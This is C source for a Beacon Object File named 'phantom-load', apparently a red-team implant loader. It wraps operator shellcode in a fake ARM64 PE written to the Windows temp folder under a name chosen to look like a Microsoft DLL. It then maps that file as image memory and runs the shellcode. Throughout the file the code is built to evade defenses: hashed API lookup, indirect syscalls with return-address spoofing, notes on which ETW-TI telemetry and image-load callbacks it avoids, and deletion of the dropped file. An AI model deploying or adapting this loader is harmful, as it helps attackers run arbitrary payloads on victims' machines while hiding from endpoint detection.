/*
 * phantom-load -- Architecture-mismatch SEC_IMAGE code execution.
 *
 * Primitive (validated on Windows 11 Build 29716):
 *
 *   Writes a minimal ARM64 PE32+ stub with x64 shellcode in .text to
 *   a temp file, then loads it via NtCreateSection(SEC_IMAGE, PAGE_READONLY).
 *   The kernel creates a MEM_IMAGE section and applies PE section
 *   characteristics to individual pages, granting PAGE_EXECUTE_READ to
 *   .text without any VirtualProtect call.  NtMapViewOfSection returns
 *   STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0x4000000E, informational success).
 *
 * Undocumented/under-documented behaviors exploited:
 *
 *   - ARM64 PE32+ passes NtCreateSection(SEC_IMAGE) validation on x64
 *     hosts despite architecture mismatch
 *
 *   - A SEC_IMAGE view takes its page protections from the PE section
 *     characteristics, not from the PAGE_READONLY value passed as
 *     SectionPageProtection.  This is not a CI bypass: the unsigned
 *     image maps only because no signing requirement is in force (it
 *     reads signing level 0, Unchecked), and PAGE_READONLY does not
 *     disable CI
 *
 *   - Kernel applies .text CNT_CODE|MEM_EXECUTE|MEM_READ characteristics
 *     to grant PAGE_EXECUTE_READ automatically -- no VirtualProtect
 *     call needed, no PROTECTVM_LOCAL ETW-TI event
 *
 *   - MEM_IMAGE (0x1000000) memory type persists on the mapped view,
 *     appearing as legitimate file-backed image memory in forensics
 *
 *   - Works identically as standard user (no elevation required)
 *
 *   - PsCallImageNotifyRoutines does not call callbacks registered via
 *     the original PsSetLoadImageNotifyRoutine, or via the Ex variant
 *     without the PS_IMAGE_NOTIFY_CONFLICTING_ARCHITECTURE flag, for an
 *     architecture-mismatched image; only callbacks registered with
 *     that flag are called
 *
 * Args:
 *   1. int:    mode (reserved, pass 0)
 *   2. binary: x64 shellcode (must be return-safe)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (self-contained, no winternl.h)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS Status;
        PVOID    Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

/* ======================================================================
 * Infrastructure headers (order: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtCreateFile                  0x15a5ecdbu
#define H_NtWriteFile                   0xd69326b2u
#define H_NtDeleteFile                  0xd914861au

/* ======================================================================
 * Constants
 * ====================================================================== */

/* PE construction */
#define PE_HDR_SIZE     0x200u
#define PE_TEXT_VA      0x1000u
#define PE_FILE_ALIGN   0x200u
#define PE_SECT_ALIGN   0x1000u
#define MAX_SC_LEN      0x100000u    /* 1 MB max shellcode */

/* File access masks */
#define FA_WRITE        0x40100000u  /* GENERIC_WRITE | SYNCHRONIZE          */
#define FA_READ_EXEC    0x00100021u  /* FILE_READ_DATA|FILE_EXECUTE|SYNCHRONIZE */

/* File disposition / options */
#define F_ATTR_NORMAL   0x80u
#define F_SHARE_READ    0x01u
#define F_SUPERSEDE     0u           /* FILE_SUPERSEDE  */
#define F_OPEN          1u           /* FILE_OPEN       */
#define F_SYNC_NONDIR   0x60u        /* SYNCHRONOUS_IO_NONALERT | NON_DIRECTORY_FILE */

/* Section access */
#define SEC_RX          0x000Cu      /* SECTION_MAP_READ | SECTION_MAP_EXECUTE */
#ifndef SEC_IMAGE
#define SEC_IMAGE       0x01000000u
#endif

/* OBJ_CASE_INSENSITIVE */
#define OBJ_CI          0x40u

/* ARM64 machine type */
#define MACHINE_ARM64   0xAA64u

/* ======================================================================
 * cli4bofs EAX zeroing -- volatile prevents dead-store elimination.
 * ====================================================================== */

static volatile int g_init = 1;

/* ======================================================================
 * Helpers (zero CRT dependency)
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static WCHAR to_hex(BYTE v)
{
    v &= 0x0F;
    return (v < 10) ? (WCHAR)(0x30 + v) : (WCHAR)(0x61 + v - 10);
}

/* ======================================================================
 * Direct indirect syscall for 11-arg NtCreateFile.
 *
 * Uses the indirect syscall gadget in ntdll but skips the return-address
 * spoof trampoline (spoof.h handles up to 10 actual args).  File I/O
 * is a normal operation -- the spoof trade-off is acceptable for
 * bypassing the 10-arg limit.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

typedef NTSTATUS (*fn_sc11_t)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define DSYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((fn_sc11_t)sc_stub)(                   \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),   \
        (ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6),   \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),(ULONG_PTR)(a9),   \
        (ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else /* TEST mode: direct call through resolved function address */

typedef NTSTATUS (NTAPI *fn_ntcf_t)(
    PHANDLE, ULONG, PVOID, PVOID, PVOID,
    ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);

#define DSYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11)     \
    ((fn_ntcf_t)((e)->fn_addr))(                                \
        (PHANDLE)(a1),(ULONG)(ULONG_PTR)(a2),(PVOID)(a3),      \
        (PVOID)(a4),(PVOID)(a5),(ULONG)(ULONG_PTR)(a6),        \
        (ULONG)(ULONG_PTR)(a7),(ULONG)(ULONG_PTR)(a8),        \
        (ULONG)(ULONG_PTR)(a9),(PVOID)(a10),                   \
        (ULONG)(ULONG_PTR)(a11))

#endif

/* ======================================================================
 * Build ARM64 PE32+ header for the given shellcode size.
 *
 * Layout:
 *   [0x000 - 0x1FF]  PE headers (DOS + COFF + PE32+ + section table)
 *   [0x200 - ...]    .text section (shellcode, written separately)
 *
 * When loaded via SEC_IMAGE on an x64 host, NtMapViewOfSection returns
 * STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0x4000000E, informational success)
 * and maps the image as MEM_IMAGE.  The kernel applies .text section
 * characteristics (CNT_CODE | MEM_EXECUTE | MEM_READ) to grant
 * PAGE_EXECUTE_READ automatically.
 * ====================================================================== */

static void build_hdr(BYTE *hdr, DWORD scLen, DWORD textRaw)
{
    BYTE *oh, *sh;
    DWORD textVirt, imgSz;

    bof_zero((volatile BYTE *)hdr, PE_HDR_SIZE);

    /* DOS header */
    hdr[0] = 0x4D; hdr[1] = 0x5A;                       /* 'MZ'          */
    *(DWORD *)(hdr + 0x3C) = 0x80;                       /* e_lfanew      */

    /* PE signature */
    *(DWORD *)(hdr + 0x80) = 0x00004550;                 /* 'PE\0\0'      */

    /* COFF header (at 0x84) */
    *(WORD *)(hdr + 0x84) = (WORD)MACHINE_ARM64;         /* Machine       */
    *(WORD *)(hdr + 0x86) = 1;                            /* NumSections   */
    *(WORD *)(hdr + 0x94) = 240;                          /* OptHdrSize    */
    *(WORD *)(hdr + 0x96) = 0x0022;                       /* EXEC|LARGE_ADDR */

    /* PE32+ optional header (at 0x98) */
    oh = hdr + 0x98;
    *(WORD *)(oh + 0)   = 0x020B;                         /* PE32+ magic   */
    *(BYTE *)(oh + 2)   = 14;                              /* LinkerVer     */
    *(DWORD *)(oh + 4)  = textRaw;                         /* SizeOfCode    */
    *(DWORD *)(oh + 16) = PE_TEXT_VA;                      /* EntryPoint    */
    *(DWORD *)(oh + 20) = PE_TEXT_VA;                      /* BaseOfCode    */
    *(ULONGLONG *)(oh + 24) = 0x0000000140000000ULL;       /* ImageBase     */
    *(DWORD *)(oh + 32) = PE_SECT_ALIGN;                   /* SectAlign     */
    *(DWORD *)(oh + 36) = PE_FILE_ALIGN;                   /* FileAlign     */
    *(WORD *)(oh + 40)  = 10;                               /* MajorOSVer    */
    *(WORD *)(oh + 48)  = 10;                               /* MajorSubsysVer*/

    textVirt = (scLen + PE_SECT_ALIGN - 1) & ~(PE_SECT_ALIGN - 1);
    if (textVirt < PE_SECT_ALIGN) textVirt = PE_SECT_ALIGN;
    imgSz = PE_TEXT_VA + textVirt;

    *(DWORD *)(oh + 56)  = imgSz;                          /* SizeOfImage   */
    *(DWORD *)(oh + 60)  = PE_HDR_SIZE;                    /* SizeOfHeaders */
    *(WORD *)(oh + 68)   = 3;                               /* Subsystem=CON */
    *(WORD *)(oh + 70)   = 0x8160;                          /* NX|DYN|HE|TS  */
    *(ULONGLONG *)(oh + 72)  = 0x100000;                    /* StackReserve  */
    *(ULONGLONG *)(oh + 80)  = 0x1000;                      /* StackCommit   */
    *(ULONGLONG *)(oh + 88)  = 0x100000;                    /* HeapReserve   */
    *(ULONGLONG *)(oh + 96)  = 0x1000;                      /* HeapCommit    */
    *(DWORD *)(oh + 108) = 16;                              /* NumRvaSizes   */

    /* .text section header (at 0x188 = 0x98 + 240) */
    sh = hdr + 0x188;
    sh[0] = '.'; sh[1] = 't'; sh[2] = 'e'; sh[3] = 'x'; sh[4] = 't';
    *(DWORD *)(sh + 8)  = scLen;                           /* VirtualSize   */
    *(DWORD *)(sh + 12) = PE_TEXT_VA;                      /* VirtualAddr   */
    *(DWORD *)(sh + 16) = scLen;                            /* SizeOfRawData */
    *(DWORD *)(sh + 20) = PE_HDR_SIZE;                     /* PtrToRawData  */
    *(DWORD *)(sh + 36) = 0x60000020;                      /* CODE|X|R      */
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    char       *sc       = NULL;
    int         scLen    = 0;
    DWORD       textRaw  = 0;
    int         created  = 0;

    PVOID       ntdll    = NULL;
    SC_ENTRY    sc_cf;    /* NtCreateFile         */
    SC_ENTRY    sc_wf;    /* NtWriteFile          */
    SC_ENTRY    sc_cs;    /* NtCreateSection      */
    SC_ENTRY    sc_mv;    /* NtMapViewOfSection   */
    SC_ENTRY    sc_uv;    /* NtUnmapViewOfSection */
    SC_ENTRY    sc_df;    /* NtDeleteFile         */
    SC_ENTRY    sc_cl;    /* NtClose              */

    NTSTATUS    st;
    HANDLE      hFile    = NULL;
    HANDLE      hSec     = NULL;
    PVOID       mapBase  = NULL;
    SIZE_T      mapSz    = 0;
    BOF_IOSB    iosb;
    BOF_OA      oa;
    BOF_USTR    uPath;

    BYTE        hdr[PE_HDR_SIZE];
    WCHAR       fpath[32];
    DWORD       pid;

    /* ---- Null-args guard (COFFLoader passes go(NULL,0)) ------------- */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    (void)BeaconDataInt(&parser);    /* mode (reserved, pass 0) */
    sc = BeaconDataExtract(&parser, &scLen);

    if (!sc || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }
    if ((DWORD)scLen > MAX_SC_LEN) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        g_init = 0; return;
    }

    /* ---- Build temp file path on stack (PID-unique, no .rdata) ----- *
     * Path: \??\C:\Windows\Temp\msd<pid_hex>.dll                       *
     * Looks like a standard Microsoft diagnostic DLL in the temp dir.   */
    pid = (DWORD)__readgsqword(0x40);  /* TEB.ClientId.UniqueProcess */

    fpath[0]  = '\\'; fpath[1]  = '?';  fpath[2]  = '?';  fpath[3]  = '\\';
    fpath[4]  = 'C';  fpath[5]  = ':';  fpath[6]  = '\\';
    fpath[7]  = 'W';  fpath[8]  = 'i';  fpath[9]  = 'n';  fpath[10] = 'd';
    fpath[11] = 'o';  fpath[12] = 'w';  fpath[13] = 's';  fpath[14] = '\\';
    fpath[15] = 'T';  fpath[16] = 'e';  fpath[17] = 'm';  fpath[18] = 'p';
    fpath[19] = '\\'; fpath[20] = 'm';  fpath[21] = 's';  fpath[22] = 'd';
    fpath[23] = to_hex((BYTE)(pid >> 12));
    fpath[24] = to_hex((BYTE)(pid >> 8));
    fpath[25] = to_hex((BYTE)(pid >> 4));
    fpath[26] = to_hex((BYTE)(pid));
    fpath[27] = '.';  fpath[28] = 'd';  fpath[29] = 'l';  fpath[30] = 'l';
    fpath[31] = 0;

    uPath.Length        = 31 * sizeof(WCHAR);
    uPath.MaximumLength = 32 * sizeof(WCHAR);
    uPath.Buffer        = fpath;

    /* ---- Module + API resolution (PEB walk, zero strings) ---------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "e0a");
        g_init = 0; return;
    }

    if (!sc_resolve(ntdll, H_NtCreateFile,         &sc_cf) ||
        !sc_resolve(ntdll, H_NtWriteFile,          &sc_wf) ||
        !sc_resolve(ntdll, H_NtCreateSection,      &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,   &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_uv) ||
        !sc_resolve(ntdll, H_NtDeleteFile,         &sc_df) ||
        !sc_resolve(ntdll, H_NtClose,              &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "e0b");
        g_init = 0; return;
    }

    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "e0c");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build PE header on stack ---------------------------------- */
    textRaw = ((DWORD)scLen + PE_FILE_ALIGN - 1) & ~(PE_FILE_ALIGN - 1);
    if (textRaw < PE_FILE_ALIGN)
        textRaw = PE_FILE_ALIGN;
    /* SizeOfCode uses aligned value; SizeOfRawData uses actual scLen
     * so the file size matches exactly, avoiding extra writes.
     * The kernel zero-fills pages beyond the file extent. */
    build_hdr(hdr, (DWORD)scLen, textRaw);

    /* ================================================================
     * Step 1: NtCreateFile -- create temp PE file for writing.
     *
     * FILE_SUPERSEDE: creates new or overwrites existing.
     * ETW-TI: none.  Minifilter: IRP_MJ_CREATE.
     * ================================================================ */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length      = sizeof(oa);
    oa.ObjectName  = &uPath;
    oa.Attributes  = OBJ_CI;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));

    st = DSYSCALL11(&sc_cf,
        &hFile, FA_WRITE, &oa, &iosb, NULL,
        F_ATTR_NORMAL, 0, F_SUPERSEDE, F_SYNC_NONDIR, NULL, 0);
    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }
    created = 1;

    /* ================================================================
     * Step 2: NtWriteFile -- write PE header (0x200 bytes).
     *
     * Synchronous I/O: sequential writes, no explicit offset.
     * ETW-TI: none.  Minifilter: IRP_MJ_WRITE.
     * ================================================================ */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL9(&sc_wf,
        hFile, NULL, NULL, NULL, &iosb,
        hdr, (ULONG)PE_HDR_SIZE, NULL, NULL);
    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2a: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }

    /* ================================================================
     * Step 3: NtWriteFile -- write shellcode (operator buffer).
     * ================================================================ */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL9(&sc_wf,
        hFile, NULL, NULL, NULL, &iosb,
        sc, (ULONG)scLen, NULL, NULL);
    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2b: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }

    /* Close write handle before SEC_IMAGE creation.
     * SizeOfRawData = scLen (exact match, no padding needed).
     * The kernel zero-fills pages beyond the file extent. */
    ISYSCALL1(&sc_cl, hFile);
    hFile = NULL;

    /* ================================================================
     * Step 5: NtCreateFile -- reopen for read + execute.
     *
     * FILE_OPEN: open existing.  FILE_SHARE_READ: allow section.
     * ================================================================ */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = DSYSCALL11(&sc_cf,
        &hFile, FA_READ_EXEC, &oa, &iosb, NULL,
        0, F_SHARE_READ, F_OPEN, F_SYNC_NONDIR, NULL, 0);
    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }

    /* ================================================================
     * Step 6: NtCreateSection(SEC_IMAGE, PAGE_READONLY)
     *
     * No signing policy is in force, so the kernel maps the unsigned
     * image (signing level 0, Unchecked).  PAGE_READONLY passed as
     * SectionPageProtection does not control the CI check and does not
     * disable CI; this is not a CI bypass.
     *
     * ETW-TI: none from this call.
     * Kernel callback: PsCallImageNotifyRoutines fires.
     * ================================================================ */
    st = ISYSCALL7(&sc_cs,
        &hSec, SEC_RX, NULL, NULL,
        PAGE_READONLY, SEC_IMAGE, hFile);

    /* Close file handle -- section holds a reference to the file.
     * This must happen even on failure to allow file deletion. */
    ISYSCALL1(&sc_cl, hFile);
    hFile = NULL;

    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }

    /* ================================================================
     * Step 7: NtMapViewOfSection into self-process.
     *
     * Returns STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0x4000000E) for
     * ARM64 on x64 -- informational success, (NTSTATUS)st >= 0.
     *
     * Memory type: MEM_IMAGE (0x1000000).
     * .text protection: PAGE_EXECUTE_READ (from PE characteristics).
     * No VirtualProtect needed: no PROTECTVM_LOCAL ETW-TI event.
     *
     * ETW: Microsoft-Windows-Kernel-Process ImageLoad EventID 5 fires
     * with the full filename.  ETW does NOT filter by architecture.
     * ================================================================ */
    st = ISYSCALL10(&sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,        /* NtCurrentProcess()       */
        &mapBase,
        0, 0, NULL,                   /* ZeroBits, Commit, Offset */
        &mapSz,
        1,                            /* ViewShare                */
        0,                            /* AllocationType           */
        PAGE_READONLY);
    if ((NTSTATUS)st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)(DWORD)st);
        goto done;
    }

    /* ================================================================
     * Step 8: Execute shellcode from MEM_IMAGE .text section.
     *
     * .text is at mapBase + PE_TEXT_VA (0x1000).
     * PAGE_EXECUTE_READ was applied by the kernel from PE section
     * characteristics -- no protection change needed.
     *
     * No thread creation: code runs in-process, in the current thread.
     * No ETW-TI thread/APC/context events.
     * ================================================================ */
    ((void (*)(void))((BYTE *)mapBase + PE_TEXT_VA))();

    /* ---- Success --------------------------------------------------- */
    BeaconPrintf(CALLBACK_OUTPUT,
        "ok 0x%llx %d",
        (unsigned long long)(ULONG_PTR)mapBase,
        scLen);

    /* ---- Cleanup --------------------------------------------------- */
done:
    if (mapBase) {
        ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, mapBase);
    }
    if (hSec) {
        ISYSCALL1(&sc_cl, hSec);
    }
    if (hFile) {
        ISYSCALL1(&sc_cl, hFile);
    }
    /* Delete temp file.  After section handle is closed, the file
     * is no longer locked.  Failure is benign (best-effort cleanup). */
    if (created) {
        BOF_OA doa;
        bof_zero((volatile BYTE *)&doa, sizeof(doa));
        doa.Length      = sizeof(doa);
        doa.ObjectName  = &uPath;
        doa.Attributes  = OBJ_CI;
        ISYSCALL1(&sc_df, &doa);
    }
    g_init = 0;

#endif /* _WIN64 */
}
